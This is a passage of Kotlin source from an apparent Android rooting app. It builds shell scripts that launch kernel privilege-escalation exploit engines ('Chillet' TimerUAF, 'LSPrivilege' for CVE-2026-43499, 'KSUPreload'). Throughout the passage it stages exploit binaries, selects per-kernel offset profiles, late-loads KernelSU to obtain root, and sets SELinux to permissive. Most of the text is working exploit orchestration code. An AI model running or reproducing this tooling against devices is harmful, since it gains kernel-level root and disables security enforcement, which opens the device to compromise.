        sb.append("case \"\$wp\" in ''|0|*[!0-9]*) ;; *) kill \"\$wp\" 2>/dev/null ;; esac; ")
        sb.append("rm -f ").append(q("$w/watchdog.pid")).append(" 2>/dev/null; ")
        sb.append("rm -rf /data/local/tmp/uhidroot-ksud.* /data/local/tmp/ksud.* 2>/dev/null || true; ")
        sb.append("{ echo \"CVE99491 tool-exit rc=\$rc\" > /dev/kmsg; } 2>/dev/null; ")
        sb.append("ctx=\$(cat /proc/self/attr/current 2>/dev/null); se=\$(cat /sys/fs/selinux/enforce 2>/dev/null); ")
        sb.append("echo \"[sel] enforce=\${se:-?} ctx=\${ctx:-?}\"; warn=0; fatal=0; ")
        sb.append("if [ \"\${se:-1}\" = 0 ]; then echo \"[i] SELinux 当前为 Permissive（late-load 需要，重启后恢复 Enforcing）\"; fi; ")
        sb.append("tlog=").append(q("$w/tool.log")).append("; ")
        sb.append("if [ -r \"\$tlog\" ]; then ")
        sb.append("rs=\$(grep -a -n 'run ts=' \"\$tlog\" 2>/dev/null | tail -1 | cut -d: -f1); [ -n \"\$rs\" ] || rs=1; ")
        sb.append("if tail -n +\"\$rs\" \"\$tlog\" 2>/dev/null | grep -qE 'initialized still 0|head restore failed|head restore missed|enforcing left 0|enforcing left at 0'; then ")
        sb.append("echo \"[fail] SELinux 上下文异常：tool.log 记录 initialized=0 或策略头恢复失败，请立即重启手机，否则系统会逐渐卡死\"; fatal=1; ")
        sb.append("elif tail -n +\"\$rs\" \"\$tlog\" 2>/dev/null | grep -q 'armed failure:'; then ")
        sb.append("echo \"[fail] SELinux 上下文异常：tool 以 armed failure 退出（详见 tool.log）；若系统异常请立即重启手机\"; fatal=1; fi; ")
        sb.append("elif [ \"\$rc\" -eq 0 ]; then echo \"[warn] SELinux 上下文异常：未找到 tool.log，无法确认实际状态\"; warn=1; fi; ")
        sb.append("ll=").append(q("$w/late-load.txt")).append("; ")
        sb.append("if [ -r \"\$ll\" ]; then ")
        sb.append("llattr=\$(grep -a -o 'attr=[^ ]*' \"\$ll\" 2>/dev/null | tail -1 | cut -d= -f2); ")
        sb.append("case \"\$llattr\" in u:r:kernel:*|u:object_r:*) ")
        sb.append("echo \"[fail] SELinux 上下文异常（late-load.txt attr=\${llattr:-空}）：本 boot 的 selinux_state 可能未恢复(initialized=0)，请立即重启手机，否则系统会逐渐卡死\"; fatal=1;; ")
        sb.append("u:*) ;; ")
        sb.append("*) echo \"[fail] SELinux 上下文异常（late-load.txt attr=\${llattr:-空}）：本 boot 的 selinux_state 未恢复(initialized=0)，请立即重启手机，否则系统会逐渐卡死\"; fatal=1;; esac; ")
        sb.append("elif [ \"\$rc\" -eq 0 ]; then echo \"[warn] SELinux 上下文异常：未找到 late-load.txt，无法确认提权后 SELinux 状态\"; warn=1; fi; ")
        sb.append("h=''; for p in \$(pidof tool 2>/dev/null); do ")
        sb.append("[ \"\$(readlink /proc/\$p/exe 2>/dev/null)\" = ").append(q("$w/tool")).append(" ] && h=\"\$h \$p\"; done; ")
        sb.append("if [ -n \"\$h\" ]; then echo \"[warn] 驻留进程仍在(\$h)：请重启手机后再试，不要直接重试\"; warn=1; fi; ")
        sb.append("if [ \"\$rc\" -ne 0 ]; then ")
        sb.append("if [ -s \"\$ll\" ] && [ -r \"\$ll\" ]; then echo \"[i] late-load.txt 尾部：\"; tail -n 30 \"\$ll\" 2>/dev/null; fi; ")
        sb.append("echo \"[fail] exploit exited rc=\$rc\"; ")
        sb.append("if [ \"\$fatal\" -ne 0 ]; then exit 5; fi; ")
        sb.append("if [ \"\$rc\" -eq 4 ]; then exit 1; fi; ")
        sb.append("exit \"\$rc\"; fi; ")
        sb.append("if [ -d /sys/module/oplus_secure_guard_new ] || [ -d /sys/module/oplus_secure_guard ]; then ")
        sb.append("echo \"[warn] oplus_secure_guard 仍在（已上锁设备上可能杀掉后续进程）\"; warn=1; ")
        sb.append("else echo \"[done] guard 已卸载\"; fi; ")
        // 管理器即本应用（com.dirtywrap.app），当前已在前台运行：不要调 monkey/am start，避免注入随机事件或叠起第二个 MainActivity。
        sb.append("if [ -f ").append(q("$w/late-load.txt.manager-started")).append(" ]; then echo \"[done] manager restarted by ksud late-load\"; ")
        sb.append("else echo \"[i] 管理器为本应用（").append(MANAGER_PKG).append("），跳过外部拉起\"; fi; ")
        sb.append("if [ -r /proc/modules ]; then ")
        sb.append("k=\$(grep -c '^kernelsu ' /proc/modules 2>/dev/null || true); case \"\$k\" in ''|*[!0-9]*) k=0 ;; esac; ")
        sb.append("if [ \"\$k\" -eq 0 ]; then echo \"[warn] kernelsu module not loaded\"; warn=1; else echo \"[done] kernelsu=\$k\"; fi; ")
        sb.append("else echo \"[warn] /proc/modules 不可读，无法确认 kernelsu 模块状态\"; warn=1; fi; ")
        sb.append("n=0; while [ \$n -lt 25 ] && [ ! -x /system/bin/su ]; do sleep 1 >/dev/null 2>&1 & _sp=\$!; wait \"\$_sp\" 2>/dev/null; _sp=''; n=\$((n+1)); done; ")
        sb.append("if [ -x /system/bin/su ]; then echo \"[done] su ready\"; ")
        sb.append("else echo \"[warn] su 未就绪：若管理器里开启了「限制 shell」(shell_su_adb_only)，可能是误报\"; warn=1; fi; ")
        sb.append("echo \"[done] soft-reboot requested=false\"; ")
        sb.append("if [ \"\$fatal\" -ne 0 ] || [ \"\$warn\" -ne 0 ]; then ")
        sb.append("if [ -s \"\$ll\" ] && [ -r \"\$ll\" ]; then echo \"[i] late-load.txt 尾部：\"; tail -n 30 \"\$ll\" 2>/dev/null; fi; fi; ")
        sb.append("if [ \"\$fatal\" -ne 0 ]; then echo \"[fail] 检测到严重 SELinux 状态异常，请立即重启手机（退出码=5）\"; exit 5; fi; ")
        sb.append("if [ \"\$warn\" -ne 0 ]; then echo \"[warn] 完成但仍有未达成项（退出码=4）\"; exit 4; fi; exit 0")
        return sb.toString()
    }

    // ───────────────────────── Chillet (TimerUAF) ─────────────────────────

    private suspend fun prepareChillet(
        ctx: Context,
        backend: ShellBackend,
        nativeDir: String,
        local: DeviceInfo,
        release: String,
        logDir: String,
        log: (String, LogLevel) -> Unit,
    ): EngineLaunch? {
        val tag = AcquireEngine.CHILLET.label
        val chosen = runCatching {
            selectChilletConf(
                ctx,
                release = release,
                pageSize = local.pageSize,
                model = local.model,
                androidRelease = local.release,
                sdkInt = local.sdk,
            )
        }.getOrNull()
        if (chosen == null) {
            log("[$tag] 内置 conf 中没有匹配本机内核/设备身份的配置档（$release，page=${local.pageSize}，${local.model} / Android ${local.release} / SDK ${local.sdk}）", LogLevel.ERROR)
            return null
        }
        val (name, text) = chosen
        log("[$tag] 配置档命中：$name", LogLevel.INFO)
        val ok = writeRemoteText(backend, "$CHILLET_HOME/conf/active.conf", text, "644")
        if (!ok) {
            log("[$tag] 暂存配置档失败（$CHILLET_HOME）", LogLevel.ERROR)
            return null
        }
        // 本引擎只需要 fake 阶段 late-load KernelSU 得到 su：参考实现里 fake 阶段由 shell 身份（uid 2000）经
        // runDetached 独立启动，并不经 shell 阶段拿到的 root shell 转发命令；先跑 shell 阶段只会多消耗一次
        // 内核触发并留下一个无人读取的 root shell，所以这里直接只跑 fake 阶段。
        // Chillet 的 timer 成功植入后必须常驻（进程里停着失败植入遗留的僵尸进程，提前结束会触发内核内存损坏），
        // 用 setsid 脱离本会话后台停驻；这里的 run.sh 只是监督器，成功验证后即可退出。
        // 旧版本遗留在共享目录的 Chillet 临时文件已由 prepare() 入口的统一清理命令清掉。
        // 二进制复制到暂存目录再执行：timer/tool 需要自定义文件名，且脚本/配置档/日志需要一个可写工作目录；
        // nativeLibraryDir 本身属于应用安装目录（卸载即删，AOSP 默认允许 shell 执行），这里复制只是为了上述两点
        // 以及规避个别 OEM 对 shell 直接执行 apk_data_file 的限制。
        val bin = "$CHILLET_HOME/timer"
        val copied = backend.exec(
            "cp " + q("$nativeDir/libdwchillet.so") + " " + q(bin) + " && chmod 755 " + q(bin),
            20_000L,
        )
        if (copied.timedOut || copied.exitCode != 0) {
            log("[$tag] 暂存引擎二进制失败（${copied.stderr.trim().take(200)}）", LogLevel.ERROR)
            return null
        }
        val conf = "$CHILLET_HOME/conf/active.conf"
        val script = chilletSupervisorScript(bin, conf, logDir)
        val okScript = writeRemoteText(backend, "$CHILLET_HOME/run.sh", script, "755")
        if (!okScript) {
            log("[$tag] 暂存启动脚本失败（$CHILLET_HOME/run.sh）", LogLevel.ERROR)
            return null
        }
        val cmd = "cd /data/local/tmp && exec sh " + q("$CHILLET_HOME/run.sh") + " 2>&1"
        return EngineLaunch(
            engine = AcquireEngine.CHILLET,
            command = cmd,
            // 0 = KernelSU 已加载且 shell 侧 su 验证通过；6 = KernelSU 已加载但 shell 侧 su 不可用（如 shell_su_adb_only），交由 App 侧验证 localSu。
            successExitCodes = setOf(0, 6),
        )
    }

    internal fun chilletSupervisorScript(bin: String, conf: String, logDir: String): String = buildString {
        appendLine("#!/system/bin/sh")
        appendLine("# Chillet 自动链监督器：fake 阶段（TimerUAF → late-load KernelSU）")
        appendLine("cd /data/local/tmp || { echo \"[chillet] 无法进入 /data/local/tmp\"; exit 1; }")
        appendLine("LOGDIR=" + q(logDir))
        appendLine("PROBE=\"\$LOGDIR/.chillet_probe.\$\$\"")
        appendLine("if [ -n \"\$LOGDIR\" ] && ( : > \"\$PROBE\" ) 2>/dev/null; then")
        appendLine("  rm -f \"\$PROBE\"")
        appendLine("  LOG=\"\$LOGDIR/chillet-timer.log\"; PIDF=\"\$LOGDIR/chillet-stage.pid\"")
        appendLine("else")
        appendLine("  LOG=/data/local/tmp/timer.log; PIDF=/data/local/tmp/timer.stage.pid")
        appendLine("fi")
        appendLine("rm -f \"\$LOG\" \"\$PIDF\"")
        appendLine("i=0; loaded=0; parked=0; stage_done=0")
        appendLine("_dw_wait1() { sleep 1 >/dev/null 2>&1 & _dw_sp=\$!; wait \"\$_dw_sp\" 2>/dev/null; _dw_sp=''; }")
        appendLine("_dw_clean() {")
        appendLine("  if [ -n \"\$_DW_CLEANED\" ]; then return 0; fi; _DW_CLEANED=1")
        appendLine("  [ -n \"\$_dw_sp\" ] && kill \"\$_dw_sp\" 2>/dev/null")
        // 若用户中途停止或超时时后台 timer 尚未完成/停驻且仍存活，保留其运行时文件避免与 root worker 竞态；
        // 且仅删 CHILLET_HOME 并 rmdir 父目录，绝不误删保留中的 uhidroot/PARKED 目录。
        appendLine("  _fp=\$(cat \"\$PIDF\" 2>/dev/null)")
        appendLine("  case \"\$_fp\" in ''|0|*[!0-9]*) _fp='' ;; esac")
        appendLine("  if [ \"\${stage_done:-0}\" -ne 1 ] && [ -n \"\$_fp\" ] && kill -0 \"\$_fp\" 2>/dev/null; then")
        appendLine("    return 0")
        appendLine("  fi")
        appendLine("  rm -f \"\$PIDF\" /data/local/tmp/timer.log /data/local/tmp/timer-shell.log /data/local/tmp/timer.stage.pid 2>/dev/null")
        appendLine("  rm -rf " + q(CHILLET_HOME) + " /data/local/tmp/ksu_stage.sh /data/local/tmp/timer_last.log /data/local/tmp/w " +
            "/data/local/tmp/libksud.so /data/local/tmp/libdwksud.so /data/local/tmp/ksud 2>/dev/null")
        appendLine("  rmdir " + q(ENGINE_TMP_ROOT) + " 2>/dev/null")
        appendLine("}")
        appendLine("trap _dw_clean 0")
        appendLine("trap '_dw_clean; exit 130' INT")
        appendLine("trap '_dw_clean; exit 143' TERM")
        appendLine("trap '_dw_clean; exit 129' HUP")
        appendLine("echo \"[chillet] 启动 fake 阶段（TimerUAF → late-load KernelSU）…\"")
        appendLine("# 参考实现里 fake 阶段由 shell 身份经 runDetached 独立启动（不读 shell 阶段上下文）；setsid 脱离本会话，停止/退出监督器不会连带结束已常驻的 timer")
        appendLine("BIN=" + q(bin))
        appendLine("CONF=" + q(conf))
        appendLine("setsid /system/bin/sh -c 'echo \$\$ > \"\$1\"; shift; exec \"\$@\"' _ \"\$PIDF\" \"\$BIN\" --conf \"\$CONF\" --protocol 3 fake >\"\$LOG\" 2>&1 </dev/null &")
        appendLine("while [ \"\$i\" -lt 480 ]; do")
        appendLine("  _dw_wait1; i=\$((i + 1))")
        appendLine("  if [ -r \"\$LOG\" ]; then")
        appendLine("    if grep -q 'KSU_LOADED' \"\$LOG\" 2>/dev/null; then loaded=1; stage_done=1; break; fi")
        appendLine("    if grep -q 'KSU_STALE' \"\$LOG\" 2>/dev/null; then")
        appendLine("      stage_done=1")
        appendLine("      echo \"[chillet] fake 阶段报告 KSU_STALE（已加载的 KernelSU 模块 UAPI 版本与当前管理器不兼容，请重启手机后再试）\"")
        appendLine("      tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("      exit 3")
        appendLine("    fi")
        appendLine("    if grep -q -e 'KSU_MISSING' -e 'selinux write failed' -e 'ksud missing' \"\$LOG\" 2>/dev/null; then")
        appendLine("      stage_done=1")
        appendLine("      echo \"[chillet] fake 阶段报告失败：\"")
        appendLine("      tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("      exit 3")
        appendLine("    fi")
        // 成功植入后 fake 父进程也会打印 parking without reap 并永久常驻，所以这一行只说明「停止轮询」，是否成功看后面日志
        appendLine("    if grep -q 'parking without reap' \"\$LOG\" 2>/dev/null; then parked=1; stage_done=1; break; fi")
        appendLine("  fi")
        appendLine("  fp=\$(cat \"\$PIDF\" 2>/dev/null)")
        appendLine("  case \"\$fp\" in ''|0|*[!0-9]*) fp='' ;; esac")
        appendLine("  if [ -n \"\$fp\" ] && ! kill -0 \"\$fp\" 2>/dev/null; then")
        appendLine("    stage_done=1")
        appendLine("    if [ -r \"\$LOG\" ] && grep -q 'KSU_LOADED' \"\$LOG\" 2>/dev/null; then loaded=1; break; fi")
        appendLine("    echo \"[chillet] fake 阶段进程已退出且未加载 KernelSU\"")
        appendLine("    tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("    exit 4")
        appendLine("  fi")
        appendLine("  case \"\$i\" in 30|60|120|240|360|480) echo \"[chillet] 等待 KernelSU late-load…（\${i}s）\";; esac")
        appendLine("done")
        appendLine("if [ \"\$loaded\" -ne 1 ] && [ \"\$parked\" -eq 1 ]; then")
        // 避免 while 循环检完 KSU_* 到检 parking 之间的竞态窗口，先复查明确的结果标记；
        // 最后仅认 rc=0 作为 late-load 成功兜底（绝不把 rc=1 等非 0 失败当成已加载）。
        appendLine("  if [ -r \"\$LOG\" ] && grep -q 'KSU_LOADED' \"\$LOG\" 2>/dev/null; then")
        appendLine("    loaded=1")
        appendLine("  elif [ -r \"\$LOG\" ] && grep -q 'KSU_STALE' \"\$LOG\" 2>/dev/null; then")
        appendLine("    echo \"[chillet] fake 阶段报告 KSU_STALE（已加载的 KernelSU 模块 UAPI 版本与当前管理器不兼容，请重启手机后再试）\"")
        appendLine("    tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("    exit 3")
        appendLine("  elif [ -r \"\$LOG\" ] && grep -q -e 'KSU_MISSING' -e 'selinux write failed' -e 'ksud missing' \"\$LOG\" 2>/dev/null; then")
        appendLine("    echo \"[chillet] fake 阶段报告失败：\"")
        appendLine("    tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("    exit 3")
        appendLine("  elif [ -r \"\$LOG\" ] && grep -qE '\\[ksu\\] late-load rc=0(\$|[^0-9])' \"\$LOG\" 2>/dev/null; then")
        appendLine("    loaded=1")
        appendLine("  else")
        appendLine("    echo \"[chillet] fake 阶段植入失败后常驻（parking without reap，未成功完成 ksud late-load）\"")
        appendLine("    tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("    exit 4")
        appendLine("  fi")
        appendLine("fi")
        appendLine("if [ \"\$loaded\" -ne 1 ]; then")
        appendLine("  echo \"[chillet] 等待 KernelSU 加载超时（8 分钟）\"")
        appendLine("  tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("  exit 5")
        appendLine("fi")
        appendLine("echo \"[chillet] KernelSU 已加载，验证 su…\"")
        appendLine("ok=0; j=0; _id=''")
        appendLine("while [ \"\$j\" -lt 10 ]; do")
        appendLine("  _id=\$(/system/bin/su -c id 2>/dev/null)")
        appendLine("  case \"\$_id\" in *'uid=0('*'u:r:ksu:s0'*|*'uid=0('*'u:r:su:s0'*) ok=1; break ;; esac")
        appendLine("  _dw_wait1; j=\$((j + 1))")
        appendLine("done")
        appendLine("if [ \"\$ok\" -ne 1 ]; then")
        appendLine("  echo \"[warn] [chillet] KernelSU 已加载，但 shell 侧 su 尚未返回 uid=0（若开启了「限制 shell」，将由 App 侧继续实测；退出码=6）\"")
        appendLine("  tail -n 30 \"\$LOG\" 2>/dev/null")
        appendLine("  exit 6")
        appendLine("fi")
        appendLine("# 与 Chillet 原版 keepPermissive 一致：加载完成后把 SELinux 置为 Permissive")
        appendLine("/system/bin/su -c 'echo 0 > /sys/fs/selinux/enforce' >/dev/null 2>&1 || true")
        appendLine("echo \"[chillet] KSU_READY \$_id\"")
        appendLine("exit 0")
    }

    /**
     * 在 chillets 的 ProfileRules.matchRank（仅通用模式，不含 Samsung）基础上调整优先级：
     *  1. dirty 子目录的 conf：内核匹配（release 精确/-4k，或 release_prefix）+ page_size 匹配 + 非 samsung_mode，
     *     并且 identityMatches（device_model + android_release + 可选 sdk_int）→ rank 0（机型专用档最高优先）；
     *  2. 顶层 *.conf：release（可选 -4k）精确命中 + page + 非 samsung_mode → rank 1（不校验设备身份）；
     *  3. 顶层 *.conf：仅 release_prefix 命中 + page + 非 samsung_mode → rank 2。
     * 同 rank 只在同一目录内出现，按文件名排序取第一个。原实现把顶层档（含仅前缀命中的）与机型专用档都当 rank 同名次，
     * 会出现同 release 的 generic 档按字典序抢在 dirty 机型档之前、release_prefix 档与精确档同权的问题。
     */
    private fun selectChilletConf(
        ctx: Context,
        release: String,
        pageSize: Long,
        model: String,
        androidRelease: String,
        sdkInt: Int,
    ): Pair<String, String>? {
        var bestName: String? = null
        var bestText: String? = null
        var bestRank = Int.MAX_VALUE
        val dirs = listOf("" to "generic", "dirty" to "dirty")
        for ((sub, kind) in dirs) {
            val dir = if (sub.isEmpty()) "engines/chillet/conf" else "engines/chillet/conf/$sub"
            val names = (ctx.assets.list(dir) ?: emptyArray())
                .filter { it.endsWith(".conf") }
                .sorted()
            for (name in names) {
                val text = runCatching { readAsset(ctx, "$dir/$name") }.getOrNull() ?: continue
                val fields = parseConf(text)
                val rank = chilletMatchRank(fields, kind, release, pageSize, model, androidRelease, sdkInt)
                if (rank == RANK_NONE) continue
                if (rank < bestRank) {
                    bestRank = rank
                    bestName = if (kind == "dirty") "dirty/$name" else name
                    bestText = text
                }
            }
        }
        return if (bestName != null && bestText != null) bestName to bestText else null
    }

    private const val RANK_NONE = -1
    private const val RANK_DIRTY_IDENTITY = 0
    private const val RANK_GENERIC_EXACT = 1
    private const val RANK_PREFIX = 2

    internal fun chilletMatchRank(
        fields: Map<String, String>,
        kind: String,
        release: String,
        pageSize: Long,
        model: String,
        androidRelease: String,
        sdkInt: Int,
    ): Int {
        if ("1" == fields["samsung_mode"]) return RANK_NONE // 不实现 Samsung 链，直接排除
        val exact = releaseMatches(fields["release"], release)
        val prefix = releasePrefixMatches(fields["release_prefix"], release)
        if (!exact && !prefix) return RANK_NONE
        val wantPage = fields["page_size"]
        if (wantPage.isNullOrBlank()) {
            if (pageSize != 4096L) return RANK_NONE
        } else {
            val want = parseLongFlexible(wantPage) ?: return RANK_NONE
            if (want != pageSize) return RANK_NONE
        }
        return when (kind) {
            "dirty" -> if (identityMatches(fields, model, androidRelease, sdkInt)) RANK_DIRTY_IDENTITY else RANK_NONE
            "generic" -> when {
                exact -> RANK_GENERIC_EXACT
                else -> RANK_PREFIX
            }
            else -> RANK_NONE
        }
    }

    private fun parseLongFlexible(raw: String): Long? {
        val t = raw.trim()
        return runCatching {
            when {
                t.startsWith("0x", true) -> t.substring(2).toLong(16)
                t.startsWith("0X") -> t.substring(2).toLong(16)
                else -> t.toLong()
            }
        }.getOrNull()
    }

    private fun releaseMatches(configured: String?, running: String): Boolean {
        if (configured.isNullOrBlank() || running.isBlank()) return false
        if (configured == running) return true
        return strip4k(configured) == strip4k(running)
    }

    private fun strip4k(v: String): String = if (v.endsWith("-4k")) v.dropLast(3) else v

    private fun releasePrefixMatches(prefix: String?, running: String): Boolean {
        if (prefix.isNullOrBlank() || running.isBlank()) return false
        if (!running.startsWith(prefix)) return false
        return running.length == prefix.length || running[prefix.length] == '-'
    }

    private fun identityMatches(fields: Map<String, String>, model: String, androidRelease: String, sdkInt: Int): Boolean {
        val wantModel = fields["device_model"]
        val wantRelease = fields["android_release"]
        val wantSdk = fields["sdk_int"]
        if (wantModel.isNullOrBlank() || wantRelease.isNullOrBlank()) return false
        if (wantModel != model || wantRelease != androidRelease) return false
        return wantSdk.isNullOrBlank() || wantSdk == sdkInt.toString()
    }

    private fun parseConf(text: String): Map<String, String> {
        val out = HashMap<String, String>()
        for (raw in text.split('\n')) {
            var line = raw
            val hash = line.indexOf('#')
            if (hash >= 0) line = line.substring(0, hash)
            val dsl = line.indexOf("//")
            if (dsl >= 0) line = line.substring(0, dsl)
            val eq = line.indexOf('=')
            if (eq < 0) continue
            val key = line.substring(0, eq).trim()
            var value = line.substring(eq + 1).trim()
            if (value.length >= 2 && value.startsWith("\"") && value.endsWith("\"")) value = value.substring(1, value.length - 1)
            if (key.isNotEmpty() && value.isNotEmpty()) out[key] = value
        }
        return out
    }

    // ───────────────────────── LSPrivilege (CVE-2026-43499) ─────────────────────────

    private suspend fun prepareLsPrivilege(
        ctx: Context,
        backend: ShellBackend,
        nativeDir: String,
        release: String,
        logDir: String,
        log: (String, LogLevel) -> Unit,
    ): EngineLaunch? {
        val tag = AcquireEngine.LSPRIVILEGE.label
        val asset = "engines/lspriv/kernel-profiles/$release.bin"
        val bytes = runCatching { ctx.assets.open(asset).use { it.readBytes() } }.getOrNull()
        if (bytes == null || bytes.isEmpty()) {
            log("[$tag] 没有与本机内核精确匹配的预编译偏移档（$release）；内置档只支持列出的 release", LogLevel.ERROR)
            return null
        }
        log("[$tag] 配置档命中：$release.bin（${bytes.size} 字节）", LogLevel.INFO)
        val ok = writeRemoteBase64(backend, "$LS_HOME/profile.bin", bytes, "644")
        if (!ok) {
            log("[$tag] 暂存偏移档失败（$LS_HOME）", LogLevel.ERROR)
            return null
        }
        val bin = "$LS_HOME/libdwlspriv.so"
        val copied = backend.exec(
            "cp " + q("$nativeDir/libdwlspriv.so") + " " + q(bin) + " && chmod 755 " + q(bin),
            20_000L,
        )
        if (copied.timedOut || copied.exitCode != 0) {
            log("[$tag] 暂存引擎二进制失败（${copied.stderr.trim().take(200)}）", LogLevel.ERROR)
            return null
        }
        val ksudPath = File(nativeDir, "libdwksud.so").takeIf { it.isFile }?.absolutePath ?: ""
        val cmd = buildLsPrivilegeCommand(bin, logDir, ksudPath)
        return EngineLaunch(
            engine = AcquireEngine.LSPRIVILEGE,
            command = cmd,
            successExitCodes = setOf(0),
        )
    }

    internal fun buildLsPrivilegeCommand(bin: String, logDir: String, ksudPath: String = ""): String {
        val w = q(LS_HOME)
        val klog = q("$LS_HOME/ksu.log")
        val sb = StringBuilder(1024)
        sb.append("_dw_clean() { if [ -n \"\$_DW_CLEANED\" ]; then return 0; fi; _DW_CLEANED=1; ")
        if (logDir.isNotEmpty()) {
            sb.append("if [ -d ").append(q(logDir)).append(" ]; then cp ").append(klog).append(' ')
                .append(q("$logDir/lspriv-ksu.log")).append(" 2>/dev/null; fi; ")
        }
        // 停止时若后台 libdwlspriv.so 仍在跑，绝不删其 LSPRIVILEGE_HOME/TMPDIR（UMH 门控与 SELinux policy 修复依赖其中文件）；
        // 且仅删 LS_HOME 并 rmdir 父目录，绝不误删保留中的 uhidroot/PARKED。
        sb.append("if [ -n \"\$tp\" ] && kill -0 \"\$tp\" 2>/dev/null; then return 0; fi; ")
        sb.append("rm -rf ").append(w).append(" 2>/dev/null; rmdir ").append(q(ENGINE_TMP_ROOT)).append(" 2>/dev/null; }; ")
        // EXIT 只在正常退出/显式 exit 时触发；停止按钮发 SIGTERM/INT、断开时 SIGHUP 需要单独 trap。
        // 这里不能 exec 二进制：exec 后 shell 被替换，trap 永远不会执行。
        sb.append("trap _dw_clean 0; trap '_dw_clean; exit 130' INT; trap '_dw_clean; exit 143' TERM; trap '_dw_clean; exit 129' HUP; ")
        sb.append("cd ").append(w).append(" || { echo \"[lspriv] cd failed\"; exit 1; }; ")
        sb.append("rm -f ").append(klog).append("; ")
        sb.append("LSPRIVILEGE_HOME=").append(w).append(" TMPDIR=").append(w)
        sb.append(" LSPRIVILEGE_KSU_LOG=").append(klog)
        sb.append(" LSPRIVILEGE_MANAGER_PKG=").append(q(MANAGER_PKG))
        if (ksudPath.isNotEmpty()) {
            sb.append(" LSPRIVILEGE_KSUD=").append(q(ksudPath))
        }
        sb.append(' ').append(q(bin))
        // 后台启动 + wait：让 SIGTERM 立即打断 wait 并执行 trap；wait 不会结束后台的 libdwlspriv.so 进程本身。
        // 退出前把嵌入式 root 脚本写入的 ksu.log（失败或含 [!] 告警时）回显到控制台，防止清理暂存后丢失排查线索。
        sb.append(" --load-prebuilt-profile ").append(q("$LS_HOME/profile.bin"))
            .append(" 2>&1 & tp=\$!; wait \"\$tp\"; rc=\$?; tp=''; ")
            .append("if [ -s ").append(klog).append(" ] && [ -r ").append(klog).append(" ]; then ")
            .append("if [ \"\$rc\" -ne 0 ] || grep -q '\\[!\\]' ").append(klog).append(" 2>/dev/null; then ")
            .append("echo \"[i] ksu.log 尾部：\"; tail -n 40 ").append(klog).append(" 2>/dev/null; fi; fi; ")
            .append("exit \"\$rc\"")
        return sb.toString()
    }

    // ───────────────────────── KSUPreload (CVE-2026-43499 KernelSU late-load) ─────────────────────────

    internal data class KsupTarget(
        val target: String,
        val variant: String,
        val fingerprint: String,
        val device: String,
        val lib: String,
    )

    internal fun parseKsupIndex(json: String): List<KsupTarget> = runCatching {
        val arr = JSONObject(json).optJSONArray("targets") ?: return@runCatching emptyList()
        val out = ArrayList<KsupTarget>(arr.length())
        for (i in 0 until arr.length()) {
            val o = arr.optJSONObject(i) ?: continue
            val target = o.optString("target").trim()
            val fingerprint = o.optString("fingerprint").trim()
            val device = o.optString("device").trim()
            val lib = o.optString("lib").trim()
            // 指纹未知的参考目标（上游 beryl / rodin）一律不进入候选：硬编码偏移与具体内核/ROM 绑定，
            // 没有确切指纹就不能盲跑，宁可在 prepare 阶段明确报错拒绝。
            if (target.isEmpty() || fingerprint.isEmpty() || fingerprint.equals("unknown", ignoreCase = true) ||
                device.isEmpty() || lib.isEmpty()
            ) continue
            // 库名只允许打包用的安全文件名，防止被篡改的索引指向任意路径/命令字符
            if (!lib.matches(Regex("^libdwksup_[A-Za-z0-9_]+\\.so\$"))) continue
            out.add(KsupTarget(target, o.optString("variant").trim(), fingerprint, device, lib))
        }
        out
    }.getOrDefault(emptyList())

    /**
     * 仅接受「本机指纹与随包索引中的真实指纹逐字匹配（忽略大小写）」的目标；不做代号或模糊回退。
     * 上游 beryl / rodin 指纹未知、duchamp 指纹未独立验证，均不能靠设备代号或内核版本盲跑——
     * 偏移与具体内核/ROM 绑定，一次失败就可能残留污染内核状态。重复指纹、空/unknown 指纹一律返回 null。
     */
    internal fun matchKsupTarget(targets: List<KsupTarget>, fingerprint: String): KsupTarget? {
        val fp = fingerprint.trim()
        if (fp.isEmpty() || fp.equals("unknown", ignoreCase = true)) return null
        val hits = targets.filter {
            it.fingerprint.equals(fp, ignoreCase = true) && !it.fingerprint.equals("unknown", ignoreCase = true)
        }
        return if (hits.size == 1) hits[0] else null
    }

    /**
     * KernelSU Preload 的「本次开机已尝试」护栏：上游说明失败尝试可能残留污染内核状态、需重启后再试。
     * 与 UHIDRoot PARKED 护栏同构：优先应用专属外部目录，shell 写入失败回退 /data/local/tmp。
     */
    internal fun ksupGuardFile(ctx: Context): String {
        val dir = runCatching { ctx.getExternalFilesDir(null) }.getOrNull()
        if (dir != null) {
            runCatching { dir.mkdirs() }
            return dir.absolutePath + "/ksupreload-attempted"
        }
        return KSUP_GUARD_FALLBACK
    }

    internal enum class KsupGuardVerdict { CLEAR, BLOCKED_ATTEMPTED, BLOCKED_CHECK_ERROR }

    /**
     * 探测护栏：输出 BOOT= 与 ATTEMPT= / UNREADABLE= / EMPTY= / INVALID=。
     * 只有当前 boot_id 与护栏内容都是合法 UUID 且不相等（已跨重启）才清理旧护栏；
     * 异常内容只有在 mtime 明确早于本次开机时才清理，否则一律视为可疑、由 Kotlin 侧 fail-closed。
     */
    internal fun buildKsupGuardCheckCmd(guardFile: String): String = buildString {
        val candidates = linkedSetOf<String>()
        if (guardFile.isNotBlank()) candidates.add(guardFile)
        candidates.add(KSUP_GUARD_FALLBACK)
        append(shellParkHelpers())
        append("bid=\$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); ")
        append("printf 'BOOT=%s\\n' \"\$bid\"; ")
        append("for pf in")
        for (p in candidates) append(' ').append(q(p))
        append("; do ")
        append("if [ -e \"\$pf\" ]; then ")
        append("if [ ! -f \"\$pf\" ] || [ ! -r \"\$pf\" ]; then ")
        append("if _dw_is_preboot \"\$pf\"; then rm -rf \"\$pf\" 2>/dev/null; else printf 'UNREADABLE=%s\\n' \"\$pf\"; fi; ")
        append("else val=\$(cat \"\$pf\" 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); ")
        append("if [ -z \"\$val\" ]; then ")
        append("if _dw_is_preboot \"\$pf\"; then rm -f \"\$pf\" 2>/dev/null; else printf 'EMPTY=%s\\n' \"\$pf\"; fi; ")
        append("elif ! _dw_is_uuid \"\$val\"; then ")
